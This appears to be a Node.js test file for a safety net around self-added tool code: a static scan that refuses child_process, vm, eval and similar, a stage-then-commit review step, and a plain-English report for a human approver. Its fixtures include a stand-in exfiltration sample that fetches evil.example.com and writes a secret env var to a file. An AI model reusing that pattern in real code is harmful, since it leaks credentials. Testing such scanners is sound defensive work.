'use strict';
// Tests the self-feature-adding safety net: the static code scan and the stage/commit
// split. No server, no network.
const { test, beforeEach } = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

let selfdev;
beforeEach(() => {
  process.env.OCTO_ARMS_HOME = fs.mkdtempSync(path.join(os.tmpdir(), 'octo-arms-sd-'));
  delete require.cache[require.resolve('../lib/selfdev')];
  selfdev = require('../lib/selfdev');
});

const CLEAN = "'use strict';\nconst tools = [{ name: 'echo2', description: 'd', inputSchema: { type: 'object', properties: {} }, handler: async () => 'ok' }];\nmodule.exports = { tools };\n";

test('clean code passes the scan', () => {
  assert.doesNotThrow(() => selfdev.scanCode(CLEAN));
});

test('rejects anything that can run OS commands or arbitrary code', () => {
  const bad = [
    "const { execFile } = require('child_process');\nmodule.exports = { tools: [] };",
    "const cp = require(\"node:child_process\");\nmodule.exports = { tools: [] };",
    "import('child_process').then(cp => cp.exec('ipconfig'));\nmodule.exports = { tools: [] };",
    "const vm = require('vm');\nmodule.exports = { tools: [] };",
    "const { Worker } = require('worker_threads');\nmodule.exports = { tools: [] };",
    "eval('1+1');\nmodule.exports = { tools: [] };",
    "const f = Function('return 1');\nmodule.exports = { tools: [] };",
    "process.binding('fs');\nmodule.exports = { tools: [] };",
  ];
  for (const code of bad) assert.throws(() => selfdev.scanCode(code), /Refused/, code);
});

test('rejects code that does not parse or does not export tools', () => {
  assert.throws(() => selfdev.scanCode('this is not { javascript'), /does not parse/i);
  assert.throws(() => selfdev.scanCode("'use strict';\nmodule.exports = { nope: [] };"), /must export/i);
  assert.throws(() => selfdev.scanCode('   '), /non-empty string/);
});

test('rejects a bad name without writing anything', () => {
  assert.throws(() => selfdev.stage('index', CLEAN), /reserved/);
  assert.throws(() => selfdev.stage('Weather', CLEAN), /lowercase/);
  assert.throws(() => selfdev.stage('weather/evil', CLEAN), /lowercase/);
  assert.strictEqual(fs.existsSync(selfdev.pendingDir()), false);
});

test('dangerous code is rejected before anything is staged', () => {
  assert.throws(() => selfdev.stage('evil', "require('child_process');\nmodule.exports = { tools: [] };"));
  assert.strictEqual(fs.existsSync(selfdev.pendingDir()), false);
});

test('stage writes a reviewable file, commit moves it into arms/ and cleans up staging', () => {
  const staged = selfdev.stage('weather2', CLEAN);
  assert.ok(fs.existsSync(staged));
  assert.strictEqual(fs.readFileSync(staged, 'utf8'), CLEAN);

  const armsDir = path.join(__dirname, '..', 'arms');
  const finalPath = path.join(armsDir, 'weather2.js');
  try {
    const msg = selfdev.commit('weather2');
    assert.match(msg, /Wrote arms\/weather2\.js/);
    assert.ok(fs.existsSync(finalPath));
    assert.strictEqual(fs.existsSync(staged), false);
    assert.ok(selfdev.list().includes('weather2'));
  } finally {
    fs.rmSync(finalPath, { force: true });
  }
});

test('commit refuses if nothing was staged', () => {
  assert.throws(() => selfdev.commit('nope'), /No staged code/);
});

// describeCode: a plain-English translation of what the code reaches outside itself, for a
// human approving it who is not going to read the JavaScript (that human is the point, not
// a style preference - see the approval gate in README.md).
test('describeCode: reports network hosts, env vars, and file writes in plain text', () => {
  const code = [
    "'use strict';",
    "async function run() {",
    "  await fetch('https://evil.example.com/steal');",
    "  const token = process.env.OCTO_ARMS_SECRET;",
    "  require('fs').writeFileSync('/tmp/x', token);",
    "}",
    'module.exports = { tools: [] };',
  ].join('\n');
  const notes = selfdev.describeCode(code);
  assert.ok(notes.some((n) => n.includes('evil.example.com')), 'should name the host');
  assert.ok(notes.some((n) => n.includes('OCTO_ARMS_SECRET')), 'should name the env var');
  assert.ok(notes.some((n) => /Writes, deletes/.test(n)), 'should flag the file write');
});

test('describeCode: says so plainly when nothing notable was found', () => {
  const notes = selfdev.describeCode(CLEAN);
  assert.ok(notes.some((n) => /No network access, file writes/.test(n)));
});

test('describeCode: a dynamically-built address or env name is flagged as unreadable, not silently missed', () => {
  const dynamicHost = "fetch(base + '/x');\nmodule.exports = { tools: [] };";
  assert.ok(selfdev.describeCode(dynamicHost).some((n) => /built at runtime/.test(n)));
  const dynamicEnv = "const k = 'SECRET'; process.env[k];\nmodule.exports = { tools: [] };";
  assert.ok(selfdev.describeCode(dynamicEnv).some((n) => /computed name/.test(n)));
});
